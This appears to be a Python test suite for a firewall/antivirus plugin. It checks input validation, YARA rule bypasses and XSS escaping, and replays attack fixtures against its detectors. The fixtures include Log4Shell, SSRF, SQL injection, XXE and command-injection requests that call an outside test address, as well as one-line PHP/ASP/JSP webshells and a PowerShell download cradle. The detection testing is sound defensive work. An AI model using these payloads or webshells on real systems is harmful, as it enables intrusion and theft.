#!/usr/bin/env python3
"""White-box code audit and offensive-technique regression suite (offline fixtures only)."""

from __future__ import annotations

import importlib.util
import io
import json
from pathlib import Path
import re
import shutil
import sqlite3
import struct
import subprocess
import sys
import tempfile
import time
import unittest
from unittest.mock import patch
import xml.etree.ElementTree as ET

REPO_ROOT = Path(__file__).resolve().parent.parent
PLUGIN_ROOT = REPO_ROOT / "opnsense-plugin"
SRC_ROOT = PLUGIN_ROOT / "src"
API_DIR = SRC_ROOT / "opnsense" / "mvc" / "app" / "controllers" / "OPNsense" / "Karamazov" / "Api"
MODELS_DIR = SRC_ROOT / "opnsense" / "mvc" / "app" / "models" / "OPNsense" / "Karamazov"
SCRIPTS_DIR = SRC_ROOT / "opnsense" / "scripts" / "OPNsense" / "Karamazov"
KARAMAZOV_UI_JS = SRC_ROOT / "opnsense" / "www" / "js" / "karamazov" / "karamazov-ui.js"
SURI_RULES_PATH = REPO_ROOT / "daemon" / "rules" / "suricata" / "karamazov-custom.rules"
YARA_RULES_PATH = REPO_ROOT / "daemon" / "rules" / "yara" / "karamazov-malware.yar"

for p in (
    SCRIPTS_DIR,
    REPO_ROOT / "daemon" / "karamazov-avd",
    REPO_ROOT / "daemon" / "karamazov-heuristics",
    REPO_ROOT / "daemon" / "karamazov-ml",
):
    if str(p) not in sys.path:
        sys.path.insert(0, str(p))

from detectors import HeuristicDetectors  # noqa: E402
from engine import HeuristicEngine, TelemetryDB  # noqa: E402
from file_heuristics import analyze_bytes  # noqa: E402
from icap_server import detect_reqmod_exploit  # noqa: E402
from findings_db import recent_findings  # noqa: E402
from responder import GraduatedResponder  # noqa: E402
from scanner import PipelineScanner  # noqa: E402
import update_feeds  # noqa: E402

try:
    import yara as _yara_ext  # type: ignore[import-not-found]
except ImportError:
    _yara_ext = None


def _find_php_binary() -> str | None:
    win_php = Path(r"C:\tools\php85\php.exe")
    if win_php.is_file():
        return str(win_php)
    return shutil.which("php")


def _load_module(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"Unable to load {path}")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


def _build_synthetic_pe(section_payload: bytes, extra_imports: bytes = b"", w_exec: bool = False) -> bytes:
    """Build a minimal PE32 binary for adversarial AV testing."""
    e_lfanew = 0x80
    dos_stub = bytearray(e_lfanew)
    dos_stub[0:2] = b"MZ"
    struct.pack_into("<I", dos_stub, 0x3C, e_lfanew)

    pe_sig = b"PE\x00\x00"
    coff = struct.pack("<HHIIIHH", 0x014C, 1, 0x5F000000, 0, 0, 0, 0x0102)
    raw_ptr = 0x200
    chars = 0xE0000020 if w_exec else 0x60000020
    body = section_payload + extra_imports
    sec_hdr = struct.pack(
        "<8sIIIIIIHHI",
        b".text\x00\x00\x00",
        len(body),
        0x1000,
        len(body),
        raw_ptr,
        0,
        0,
        0,
        0,
        chars,
    )
    header = bytes(dos_stub) + pe_sig + coff + sec_hdr
    return header.ljust(raw_ptr, b"\x00") + body


class TestWhiteboxCodeAudit(unittest.TestCase):
    """Regression proofs for all 5 Part 1 blocking bugs + end-to-end XSS/PP checks."""

    def test_01_php85_array_param_fuzzing_zero_ewarnings(self) -> None:
        php_bin = _find_php_binary()
        self.assertIsNotNone(php_bin, "PHP CLI binary required for PHP 8.5 array fuzzing test")

        harness = r'''<?php
namespace OPNsense\Core {
    class Backend {
        public function configdpRun(string $action, array $params = []) {
            return json_encode(['ok' => true]);
        }
    }
    class Config {
        private static ?Config $inst = null;
        public static function getInstance(): Config {
            if (self::$inst === null) { self::$inst = new Config(); }
            return self::$inst;
        }
        public function lock(): void {}
        public function save(array $meta = []): void {}
    }
}
namespace OPNsense\Base {
    class MockRequest {
        public bool $post = false;
        public array $postData = [];
        public array $getData = [];
        public array $headers = [];
        public function isPost(): bool { return $this->post; }
        public function hasPost(string $k): bool { return array_key_exists($k, $this->postData); }
        public function getPost(?string $k = null) { return $k === null ? $this->postData : ($this->postData[$k] ?? null); }
        public function get(?string $k = null) { return $k === null ? $this->getData : ($this->getData[$k] ?? null); }
        public function getHeader(string $k): string { return $this->headers[$k] ?? ''; }
    }
    class ApiControllerBase {
        public MockRequest $request;
        public function __construct() { $this->request = new MockRequest(); }
        protected function sessionClose(): void {}
        protected function throwReadOnly(): void {}
        protected function configdStream(string $action, array $params = [], array $headers = [], int $timeout = 60) {
            return ['streamed' => true, 'action' => $action, 'params' => $params];
        }
    }
    class ApiMutableServiceControllerBase extends ApiControllerBase {}
    class ApiMutableModelControllerBase extends ApiControllerBase {
        protected static $internalModelName = 'karamazov';
        protected static $internalModelClass = '';
        protected function getModel() { return new \stdClass(); }
        public function setAction() { return ['result' => 'saved']; }
        protected function validate($node = null, $prefix = '') { return ['validations' => []]; }
        protected function save($validateFullModel = false, $disable_validation = false) { return ['result' => 'saved']; }
    }
}
namespace OPNsense\Base\Messages {
    class Message {
        public string $msg;
        public string $field;
        public function __construct(string $msg, string $field = '') {
            $this->msg = $msg;
            $this->field = $field;
        }
    }
    class MessageList {
        public array $items = [];
        public function appendMessage(Message $m): void { $this->items[] = $m; }
    }
}
namespace OPNsense\Base {
    class BaseModel {
        public function performValidation($validateFullModel = false) {
            return new \OPNsense\Base\Messages\MessageList();
        }
    }
}
namespace {
    if (!function_exists('gettext')) {
        function gettext(string $msg): string { return $msg; }
    }
    set_error_handler(function (int $severity, string $message, string $file, int $line): bool {
        fwrite(STDERR, "PHP_WARNING_TRAP: [$severity] $message at $file:$line\n");
        exit(99);
    });

    $apiDir = $argv[1];
    $modelsDir = $argv[2];
    require_once $apiDir . '/ServiceController.php';
    require_once $apiDir . '/ThreatsController.php';
    require_once $apiDir . '/PolicyController.php';
    require_once $apiDir . '/SettingsController.php';
    require_once $modelsDir . '/Karamazov.php';

    // 1. ServiceController array fuzzing (GET & POST & direct arg)
    $svc = new \OPNsense\Karamazov\Api\ServiceController();
    $svc->request->getData = ['service' => ['all']];
    $res = $svc->statusAction();
    if (($res['ok'] ?? true) !== false) { exit(10); }
    $svc->request->getData = [];
    $svc->request->post = true;
    $svc->request->postData = ['service' => ['karamazov_dpid']];
    $res = $svc->startAction();
    if (($res['ok'] ?? true) !== false || ($res['result'] ?? '') !== 'failed') { exit(11); }
    $res = $svc->restartAction(['all']);
    if (($res['ok'] ?? true) !== false || ($res['result'] ?? '') !== 'failed') { exit(12); }

    // 2. ThreatsController array fuzzing across all GET and POST parameters
    $thr = new \OPNsense\Karamazov\Api\ThreatsController();
    foreach ([
        ['limit' => ['10']],
        ['offset' => ['0']],
        ['zone' => ['LAB']],
        ['detector' => ['c2_beacon']],
        ['search' => ['evil']],
    ] as $getCase) {
        $thr->request->getData = $getCase;
        $out = $thr->queryAction();
        if (($out['ok'] ?? true) !== false) { exit(20); }
    }
    $thr->request->getData = ['since_id' => ['42']];
    $streamOut = $thr->streamAction();
    if (($streamOut['ok'] ?? true) !== false) { exit(21); }

    $thr->request->post = true;
    foreach ([
        ['ip' => ['203.0.113.10'], 'ttl' => '900', 'reason' => 'test'],
        ['ip' => '203.0.113.10', 'ttl' => ['900'], 'reason' => 'test'],
        ['ip' => '203.0.113.10', 'ttl' => '900', 'reason' => ['test']],
    ] as $postCase) {
        $thr->request->postData = $postCase;
        $out = $thr->banAction();
        if (($out['ok'] ?? true) !== false) { exit(22); }
    }
    $thr->request->postData = ['ip' => ['203.0.113.10']];
    if (($thr->unbanAction()['ok'] ?? true) !== false) { exit(23); }
    $thr->request->postData = ['sha256' => [str_repeat('a', 64)]];
    if (($thr->quarantineDeleteAction()['ok'] ?? true) !== false) { exit(24); }

    // 3. PolicyController array fuzzing
    $pol = new \OPNsense\Karamazov\Api\PolicyController();
    $pol->request->post = true;
    $pol->request->postData = ['target' => ['previous']];
    if (($pol->mlRollbackAction()['ok'] ?? true) !== false) { exit(30); }
    $pol->request->postData = ['rules' => ['rule a { condition: filesize > 0 }']];
    if (($pol->validateYaraAction()['ok'] ?? true) !== false) { exit(31); }

    // 4. SettingsController customYaraRules validation
    $set = new \OPNsense\Karamazov\Api\SettingsController();
    $set->request->post = true;
    $set->request->postData = ['karamazov' => ['antivirus' => ['customYaraRules' => 'import "cuckoo" rule x { strings: $a = "abcd" condition: $a }']]];
    $setOut = $set->setAction();
    if (($setOut['result'] ?? '') !== 'failed') { exit(32); }

    echo "PHP85_ARRAY_FUZZ_ZERO_WARNINGS_OK\n";
}
'''
        with tempfile.TemporaryDirectory() as tmpdir:
            p = Path(tmpdir) / "fuzz.php"
            p.write_text(harness, encoding="utf-8")
            proc = subprocess.run(
                [php_bin, str(p), str(API_DIR), str(MODELS_DIR)],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(
                proc.returncode,
                0,
                f"PHP 8.5 array fuzzing failed (rc={proc.returncode}): {proc.stdout}\n{proc.stderr}",
            )
            self.assertIn("PHP85_ARRAY_FUZZ_ZERO_WARNINGS_OK", proc.stdout)
            self.assertEqual(proc.stderr.strip(), "")

    def test_02_yara_lexer_bypasses_and_non_fp_cases(self) -> None:
        php_bin = _find_php_binary()
        self.assertIsNotNone(php_bin)

        harness = r'''<?php
namespace OPNsense\Base { class ApiControllerBase {} }
namespace OPNsense\Base\Messages {
    class Message {
        public string $msg;
        public string $field;
        public function __construct(string $msg, string $field = '') { $this->msg = $msg; $this->field = $field; }
    }
    class MessageList {
        public array $items = [];
        public function appendMessage(Message $m): void { $this->items[] = $m; }
    }
}
namespace OPNsense\Base {
    class BaseModel {
        public function performValidation($validateFullModel = false) { return new \OPNsense\Base\Messages\MessageList(); }
    }
}
namespace {
    if (!function_exists('gettext')) {
        function gettext(string $msg): string { return $msg; }
    }
    require_once $argv[1] . '/YaraValidator.php';
    require_once $argv[1] . '/Karamazov.php';
    use OPNsense\Karamazov\YaraValidator;

    // Non-FP 1: URL inside string literal (contains //)
    $urlRule = "rule url_payload {\n  strings:\n    \$u = \"http://evil.example/payload\"\n  condition:\n    filesize < 1048576 and \$u\n}\n";
    $r1 = YaraValidator::validate($urlRule);
    if (empty($r1['ok'])) { fwrite(STDERR, "URL rule FP: " . implode('; ', $r1['errors']) . "\n"); exit(1); }

    // Non-FP 2: Escaped braces inside /.../ regex
    $braceRxRule = "rule escaped_brace_rx {\n  strings:\n    \$r = /foo\\{1,3\\}bar/\n  condition:\n    filesize < 1024 and \$r\n}\n";
    $r2 = YaraValidator::validate($braceRxRule);
    if (empty($r2['ok'])) { fwrite(STDERR, "Escaped brace regex FP: " . implode('; ', $r2['errors']) . "\n"); exit(2); }

    // Non-FP 3: Arithmetic division `/` in condition must not trigger unclosed regex
    $divRule = "rule div_test {\n  strings:\n    \$a = \"abcd\"\n  condition:\n    \$a and filesize / 2 > 10\n}\n";
    $r3 = YaraValidator::validate($divRule);
    if (empty($r3['ok'])) { fwrite(STDERR, "Division operator FP: " . implode('; ', $r3['errors']) . "\n"); exit(7); }

    // Non-FP 4: Full repository daemon/rules/yara/karamazov-malware.yar must validate cleanly
    $repoYara = file_get_contents($argv[2]);
    $rRepo = YaraValidator::validate($repoYara);
    if (empty($rRepo['ok'])) { fwrite(STDERR, "Repo karamazov-malware.yar rejected: " . implode('; ', $rRepo['errors']) . "\n"); exit(8); }

    // Bypass 1: "/*" inside string must NOT hide import "cuckoo"
    $commentHideBypass = "rule s_hide {\n  strings:\n    \$s = \"/*\"\n  condition:\n    filesize < 1024 and \$s\n}\nimport \"cuckoo\"\nrule r2 {\n  strings:\n    \$a = \"abcd\"\n  condition:\n    \$a\n}\n";
    if (!empty(YaraValidator::validate($commentHideBypass)['ok'])) { fwrite(STDERR, "String /* bypass not caught\n"); exit(3); }

    // Bypass 1b: include opens other files while the rules are compiled as root; as text in a string it is fine
    $plain = "rule p {\n  strings:\n    \$a = \"include \\\"x\\\"\"\n  condition:\n    \$a\n}\n";
    if (empty(YaraValidator::validate($plain)['ok'])) { fwrite(STDERR, "include in a string FP\n"); exit(9); }
    foreach (["include \"/etc/passwd\"\n", "include/* x */\"/etc/passwd\"\n"] as $inc) {
        if (!empty(YaraValidator::validate($inc . $plain)['ok'])) { fwrite(STDERR, "include not caught\n"); exit(10); }
    }

    // Bypass 2: Nested quantifier and overlapping alternation ReDoS patterns
    foreach ([
        "rule redos1 {\n  strings:\n    \$r = /(a+)+/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos2 {\n  strings:\n    \$r = /([a-z]+)*/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos3 {\n  strings:\n    \$r = /(.)*/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos4 {\n  strings:\n    \$r = /foo.{0,}bar/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos5 {\n  strings:\n    \$r = /(a|aa)+/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos6 {\n  strings:\n    \$r = /(a?)+/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos7 {\n  strings:\n    \$r = /(a+)+b/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos8 {\n  strings:\n    \$r = /(a|ab)*/\n  condition:\n    filesize < 1024 and \$r\n}\n",
        "rule redos9 {\n  strings:\n    \$r = /([a-z]|x+)+/\n  condition:\n    filesize < 1024 and \$r\n}\n",
    ] as $idx => $badRx) {
        if (!empty(YaraValidator::validate($badRx)['ok'])) { fwrite(STDERR, "ReDoS bypass #$idx not caught\n"); exit(4); }
    }

    // Bypass 3: "abcd" in meta: alone must NOT satisfy $hasAnchoredString
    $metaBypass = "rule meta_only {\n  meta:\n    author = \"abcd\"\n  strings:\n    \$s = \"ab\"\n  condition:\n    \$s\n}\n";
    if (!empty(YaraValidator::validate($metaBypass)['ok'])) { fwrite(STDERR, "Meta-only anchor bypass not caught\n"); exit(5); }

    // Karamazov::performValidation: invalid customYaraRules, zone name rules, ICAP needs an opted-in zone.
    $mdl = new \OPNsense\Karamazov\Karamazov();
    $mkField = function (string $val, string $ref) {
        return new class($val, $ref) {
            public string $__reference;
            private string $s;
            public function __construct(string $s, string $ref) { $this->s = $s; $this->__reference = $ref; }
            public function __toString(): string { return $this->s; }
        };
    };
    $mkNode = function (array $vals, string $prefix = '') use ($mkField) {
        return new class($vals, $prefix, $mkField) {
            private array $v; private string $p; private $f;
            public function __construct(array $v, string $p, $f) { $this->v = $v; $this->p = $p; $this->f = $f; }
            public function __get(string $k) {
                $val = $this->v[$k] ?? '';
                if (is_object($val)) { return $val; }
                return ($this->f)((string)$val, $this->p . $k);
            }
        };
    };
    $zoneRows = [
        'u1' => $mkNode(['enabled' => '1', 'name' => 'home', 'interfaces' => 'lan', 'mode' => 'monitor', 'icap' => '0'], 'zones.zone.u1.'),
        'u2' => $mkNode(['enabled' => '1', 'name' => 'HOME', 'interfaces' => 'lan,opt1', 'mode' => 'enforce', 'icap' => '0'], 'zones.zone.u2.'),
        'u3' => $mkNode(['enabled' => '1', 'name' => 'unzoned', 'interfaces' => 'opt1', 'mode' => 'monitor', 'icap' => '0'], 'zones.zone.u3.'),
    ];
    $zoneList = new class($zoneRows) {
        private array $rows;
        public function __construct(array $r) { $this->rows = $r; }
        public function iterateItems() { foreach ($this->rows as $k => $v) { yield $k => $v; } }
    };
    $mdl->inspection = $mkNode(['enableIcap' => '1', 'clamdMode' => 'local'], 'inspection.');
    $mdl->general = $mkNode(['memoryCapMb' => '4096'], 'general.');
    $mdl->heuristics = $mkNode(['alertThreshold' => '40', 'banShortThreshold' => '70', 'banLongThreshold' => '90'], 'heuristics.');
    $mdl->antivirus = $mkNode(['customYaraRules' => $metaBypass], 'antivirus.');
    $mdl->zones = $mkNode(['protectedCidrs' => '', 'zone' => $zoneList, 'dnsResolverIp' => '1:2:3',
        'syslogServerIp' => '2001:db8::1'], 'zones.');
    $feedList = new class([
        'f1' => $mkNode(['enabled' => '1', 'name' => 'mylist'], 'custom.feed.f1.'),
        'f2' => $mkNode(['enabled' => '1', 'name' => 'MyList'], 'custom.feed.f2.'),
    ]) {
        private array $rows;
        public function __construct(array $r) { $this->rows = $r; }
        public function iterateItems() { foreach ($this->rows as $k => $v) { yield $k => $v; } }
    };
    $mdl->custom = $mkNode(['feed' => $feedList, 'ipBlocklist' => str_repeat('a', 4 * 1024 * 1024 + 1),
        'domainBlocklist' => '', 'sha256Blocklist' => '', 'suricataRules' => ''], 'custom.');
    $msgs = $mdl->performValidation();
    $fields = array_map(fn($m) => $m->field, $msgs->items);
    foreach ([
        'antivirus.customYaraRules',      // bad YARA
        'zones.zone.u2.name',             // duplicate name (case-insensitive)
        'zones.zone.u3.name',             // UNZONED is reserved
        'zones.zone.u3.interfaces',       // opt1 already in HOME
        'inspection.enableIcap',          // no zone opted in to proxy scanning
        'custom.feed.f2.name',            // duplicate custom feed name (case-insensitive)
        'custom.ipBlocklist',             // pasted list over 4 MiB
        'zones.dnsResolverIp',            // passes the pattern of the form, but is no address
    ] as $want) {
        if (!in_array($want, $fields, true)) {
            fwrite(STDERR, "Karamazov::performValidation missed $want; got: " . implode(',', $fields) . "\n");
            exit(6);
        }
    }

    if (in_array('zones.syslogServerIp', $fields, true)) { fwrite(STDERR, "A valid address was refused\n"); exit(11); }

    echo "YARA_LEXER_AUDIT_OK\n";
}
'''
        with tempfile.TemporaryDirectory() as tmpdir:
            p = Path(tmpdir) / "yara_audit.php"
            p.write_text(harness, encoding="utf-8")
            proc = subprocess.run(
                [php_bin, str(p), str(MODELS_DIR), str(YARA_RULES_PATH)],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 0, f"{proc.stdout}\n{proc.stderr}")
            self.assertIn("YARA_LEXER_AUDIT_OK", proc.stdout)

    def test_03_query_db_overflow_and_surrogate_resistance(self) -> None:
        query_db = _load_module("query_db_adv_mod", SCRIPTS_DIR / "query_db.py")
        with tempfile.TemporaryDirectory() as tmpdir:
            db_path = Path(tmpdir) / "karamazov.db"
            db = TelemetryDB(db_path=db_path)
            db.close()

            # 10**30 since_id must clamp cleanly without OverflowError
            res_huge = query_db.query_stream_once(db_path, since_id=10**30, limit=10)
            self.assertTrue(res_huge["ok"])
            self.assertEqual(res_huge["last_id"], query_db.MAX_SQLITE_INT64)
            self.assertEqual(res_huge["items"], [])

            # Lone UTF-16 surrogates (\udce2) in search/zone/detector must not raise UnicodeEncodeError
            res_surr = query_db.query_events(
                db_path,
                zone="LAB\udce2",
                detector="c2\udce2_beacon",
                search="payload\udce2test",
            )
            self.assertTrue(res_surr["ok"])
            encoded = json.dumps(res_surr).encode("utf-8")
            self.assertTrue(encoded)

    def test_04_karamazov_xml_zone_name_mask_and_update_feeds_fec0_ssrf(self) -> None:
        karamazov_xml = ET.parse(MODELS_DIR / "Karamazov.xml").getroot()
        mask = karamazov_xml.findtext("items/zones/zone/name/Mask")
        self.assertIsNotNone(mask)
        self.assertEqual(mask, "/^[A-Za-z][A-Za-z0-9_]{0,15}$/D")

        # Simulate PCRE mask check via PHP preg_match so \n / \r are rejected even with PCRE
        php_bin = _find_php_binary()
        self.assertIsNotNone(php_bin)
        rx = "/^[A-Za-z][A-Za-z0-9_]{0,15}$/D"
        php_check = subprocess.run(
            [
                php_bin,
                # zend.assertions defaults to -1 in production php.ini, which skips assert() entirely.
                "-d",
                "zend.assertions=1",
                "-d",
                "assert.exception=1",
                "-r",
                f'assert(preg_match("{rx}", "HOME") === 1); '
                f'assert(preg_match("{rx}", "IOT_2") === 1); '
                f'assert(preg_match("{rx}", "LAB\\n") === 0); '
                f'assert(preg_match("{rx}", "LAB\\r\\n") === 0); '
                f'assert(preg_match("{rx}", "1ABC") === 0); '
                f'assert(preg_match("{rx}", "A B") === 0); '
                f'assert(preg_match("{rx}", "ABCDEFGHIJKLMNOPQ") === 0);',
            ],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(php_check.returncode, 0, php_check.stderr)

        # Every end-anchored validator needs PCRE_DOLLAR_ENDONLY (D), or "$" also matches before a trailing "\n".
        import re as _re
        for path in [MODELS_DIR / "Karamazov.xml", MODELS_DIR / "Karamazov.php"] + list(
            (MODELS_DIR.parents[2] / "controllers" / "OPNsense" / "Karamazov" / "Api").glob("*.php")
        ):
            text = path.read_text(encoding="utf-8")
            for pattern in _re.findall(r"/\^[^'\"<]*\$/([a-zA-Z]*)['\"<]", text):
                self.assertIn("D", pattern, f"{path.name}: end-anchored regex without D modifier")

        # update_feeds.py fec0::/10 SSRF block
        self.assertTrue(update_feeds.is_ssrf_blocked_ip("fec0::1"))
        self.assertTrue(update_feeds.is_ssrf_blocked_ip("fec0::ffff"))
        with self.assertRaises(update_feeds.FeedSecurityError):
            update_feeds.validate_feed_url("https://[fec0::1]/feed.txt")

    def test_05_stored_xss_and_prototype_pollution_end_to_end(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            db_path = Path(tmpdir) / "xss_e2e.db"
            db = TelemetryDB(db_path=db_path)
            eng = HeuristicEngine(
                detectors=HeuristicDetectors(),
                responder=GraduatedResponder(enforcer_sender=lambda _: None, syslog_sender=lambda *_: None),
                db=db,
            )
            eng.process_event(
                {
                    "ts": 1000.0,
                    "event_type": "tls",
                    "tls_version": "TLSv1",
                    "src_ip": "172.16.20.44",
                    "dst_ip": "203.0.113.44",
                    "dst_port": 443,
                    "proto": "TCP",
                    "vlan_zone": "LAB",
                    "sni": "<script>alert(1)</script>",
                    "http_host": "evil.example",
                    "user_agent": '"><img src=x onerror=alert(1)>',
                    "ja4": "t13d1516h2_8daaf6152771_e5627efa2ab1",
                }
            )
            db.close()

            query_db = _load_module("query_db_xss_mod", SCRIPTS_DIR / "query_db.py")
            res = query_db.query_events(db_path, limit=10)
            self.assertEqual(len(res["items"]), 1)
            row = res["items"][0]
            self.assertNotIn("<script", row["sni"].lower())
            self.assertNotIn("onerror=", row["summary"].lower())

            node_bin = shutil.which("node")
            if node_bin:
                js_test = r"""
const assert = require("assert");
const ui = require(process.argv[1]);
const row = JSON.parse(process.argv[2]);
const ppPayload = JSON.parse('{"__proto__":{"polluted":"yes"},"constructor":{"prototype":{"pwn":"yes"}},"summary":"<img src=x onerror=alert(1)>"}');

// Verify escapeText and safe formatter neutralize HTML and never pollute Object.prototype
const formatted = ui.karamazovSafeTextFormatter({ id: "summary" }, ppPayload);
assert.strictEqual(formatted.indexOf("<img"), -1);
assert.strictEqual(({}).polluted, undefined);
assert.strictEqual(({}).pwn, undefined);
assert.strictEqual(ui.escapeText(row.sni).indexOf("<script"), -1);
console.log("XSS_PP_E2E_OK");
"""
                proc = subprocess.run(
                    [node_bin, "-e", js_test, str(KARAMAZOV_UI_JS), json.dumps(row)],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(proc.returncode, 0, proc.stderr)
                self.assertIn("XSS_PP_E2E_OK", proc.stdout)


class TestOffensiveTechniquesAndEvasion(unittest.TestCase):
    """Replay nuclei/ffuf/sqlmap/Log4Shell/edr-bypass-re/nmap/dnslog technique fixtures + benign controls."""

    def test_01_icap_reqmod_and_suricata_web_exploit_ttps(self) -> None:
        attack_cases = [
            ("log4shell_lower_default", b"GET / HTTP/1.1\r\nX-Api: ${${lower:j}ndi:${::-l}dap://203.0.113.5/a}\r\n\r\n", b""),
            ("log4shell_html_ent", b"GET / HTTP/1.1\r\nX-Api: &#x24;{jndi:rmi://203.0.113.5/x}\r\n\r\n", b""),
            ("ssti_jinja", b"POST /render HTTP/1.1\r\n\r\n", b"tpl={{7*7}}"),
            ("ssti_config", b"GET /?q={{config.SECRET_KEY}} HTTP/1.1\r\n\r\n", b""),
            ("ssti_spring", b"POST /eval HTTP/1.1\r\n\r\n", b"expr=${T(java.lang.Runtime)}"),
            ("ssrf_v4mapped", b"GET /proxy?u=http://[::ffff:169.254.169.254]/latest/meta-data/ HTTP/1.1\r\n\r\n", b""),
            ("ssrf_dec_ip", b"GET /proxy?u=http://2852039166/latest/meta-data/ HTTP/1.1\r\n\r\n", b""),
            ("ssrf_octal", b"GET /proxy?u=http://0177.0.0.1/admin HTTP/1.1\r\n\r\n", b""),
            ("ssrf_hex", b"GET /proxy?u=http://0x7f.0.0.1/admin HTTP/1.1\r\n\r\n", b""),
            ("ssrf_gcp", b"GET /proxy?u=http://metadata.google.internal/computeMetadata/v1/ HTTP/1.1\r\n\r\n", b""),
            ("sqli_unquoted_or", b"GET /item?id=1%20OR%201=1 HTTP/1.1\r\n\r\n", b""),
            ("sqli_union_comment", b"GET /item?id=1%20UNION/**/SELECT%201,2 HTTP/1.1\r\n\r\n", b""),
            ("sqli_waitfor", b"POST /login HTTP/1.1\r\n\r\n", b"u=admin'; WAITFOR DELAY '0:0:5'--"),
            ("sqli_sleep", b"GET /item?id=1%20AND%20SLEEP(5) HTTP/1.1\r\n\r\n", b""),
            ("xxe_param_ent", b"POST /xml HTTP/1.1\r\n\r\n", b'<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://203.0.113.5/e.dtd">%dtd;]>'),
            ("cmd_semicolon_curl", b"POST /ping HTTP/1.1\r\n\r\n", b"host=127.0.0.1; curl http://203.0.113.5/p"),
            ("cmd_pipe_id", b"POST /ping HTTP/1.1\r\n\r\n", b"host=127.0.0.1 | id"),
            ("cmd_backtick", b"GET /?h=`whoami` HTTP/1.1\r\n\r\n", b""),
            ("cmd_subshell", b"GET /?h=$(whoami) HTTP/1.1\r\n\r\n", b""),
            ("trav_doubled", b"GET /files?p=....//....//etc/passwd HTTP/1.1\r\n\r\n", b""),
            ("trav_env", b"GET /download?p=..%2f..%2f.env HTTP/1.1\r\n\r\n", b""),
            ("ua_sqlmap", b"GET / HTTP/1.1\r\nUser-Agent: sqlmap/1.8.4#stable\r\n\r\n", b""),
            ("ua_ffuf", b"GET / HTTP/1.1\r\nUser-Agent: Fuzz Faster U Fool v2.1.0\r\n\r\n", b""),
            ("ua_nuclei", b"GET / HTTP/1.1\r\nUser-Agent: Nuclei - Open-source project\r\n\r\n", b""),
            ("ua_nikto", b"GET / HTTP/1.1\r\nUser-Agent: Mozilla/5.00 (Nikto/2.1.6)\r\n\r\n", b""),
        ]
        for label, hdr, body in attack_cases:
            with self.subTest(case=label):
                self.assertIsNotNone(detect_reqmod_exploit(hdr, body), f"Missed REQMOD TTP: {label}")

        benign_cases = [
            b"GET /docs/index.html HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=abc; id=42\r\n\r\n",
            b"GET /api/v1/health HTTP/1.1\r\nHost: api.example.com\r\nUser-Agent: curl/8.5.0\r\n\r\n",
            b"GET /feed.json HTTP/1.1\r\nHost: feeds.example.com\r\nUser-Agent: python-urllib/3.12\r\n\r\n",
        ]
        for hdr in benign_cases:
            self.assertIsNone(detect_reqmod_exploit(hdr, b""), f"False positive on benign request: {hdr!r}")

        # Verify Suricata custom rules cover SID 9100033-9100039 and pass syntax validation
        suri_text = SURI_RULES_PATH.read_text(encoding="utf-8")
        validated = update_feeds.validate_suricata_rule_syntax(suri_text)
        self.assertGreaterEqual(len(validated), 39)
        for sid in range(9100033, 9100040):
            self.assertIn(f"sid:{sid};", suri_text)

    def test_02_edr_bypass_re_av_heuristics_and_yara(self) -> None:
        scanner = PipelineScanner(
            yara_rules_path=YARA_RULES_PATH if _yara_ext is not None else None,
        )

        # 1. One-line PHP / ASP / JSP webshells
        php_sys = b"<?php system($_GET['cmd']); ?>"
        php_eval = b"<?php eval($_POST['x']); ?>"
        asp_eval = b'<% eval request("cmd") %>'
        jsp_exec = b'<%@ page import="java.io.*" %><% Runtime.getRuntime().exec(request.getParameter("c")); %>'
        for name, payload in (
            ("shell.php", php_sys),
            ("eval.php", php_eval),
            ("cmd.asp", asp_eval),
            ("cmd.jsp", jsp_exec),
        ):
            rep = analyze_bytes(payload, filename=name)
            self.assertGreaterEqual(rep.score, 75, f"Webshell {name} scored {rep.score}")
            verdict = scanner.scan_bytes(payload, filename=name)
            self.assertTrue(verdict.malicious, f"Webshell {name} not flagged")

        # 2. Direct-syscall PE loader
        syscall_pe = _build_synthetic_pe(
            b"\x90" * 64,
            extra_imports=b"\x00NtAllocateVirtualMemory\x00NtWriteVirtualMemory\x00NtCreateThreadEx\x00NtProtectVirtualMemory\x00",
        )
        rep_sys = analyze_bytes(syscall_pe, filename="loader.exe")
        self.assertGreaterEqual(rep_sys.score, 75)
        self.assertTrue(scanner.scan_bytes(syscall_pe, filename="loader.exe").malicious)

        # 3. PowerShell / VBS cradles
        ps_enc = b"powershell.exe -NoP -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
        ps_dl = b"$wc = New-Object Net.WebClient; IEX ($wc.DownloadString('http://203.0.113.5/s.ps1'))"
        vbs_wsh = b'Set s = CreateObject("WScript.Shell")\ns.Run "cmd.exe /c whoami", 0'
        for name, payload in (("stage.ps1", ps_enc), ("dl.ps1", ps_dl), ("run.vbs", vbs_wsh)):
            rep_cradle = analyze_bytes(payload, filename=name)
            self.assertGreaterEqual(rep_cradle.score, 75, f"Cradle {name} scored {rep_cradle.score}")

        # 4. PDF /OpenAction + /JS (without /JavaScript)
        pdf_js = b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JS /JS (app.alert(1)) >> endobj\n%%EOF\n"
        rep_pdf = analyze_bytes(pdf_js, filename="doc.pdf", declared_mime="application/pdf")
        self.assertTrue(any(r.startswith("pdf_active_actions") for r in rep_pdf.reasons))
        yara_text = YARA_RULES_PATH.read_text(encoding="utf-8")
        self.assertIn("Karamazov_PE_Syscall_Loader", yara_text)
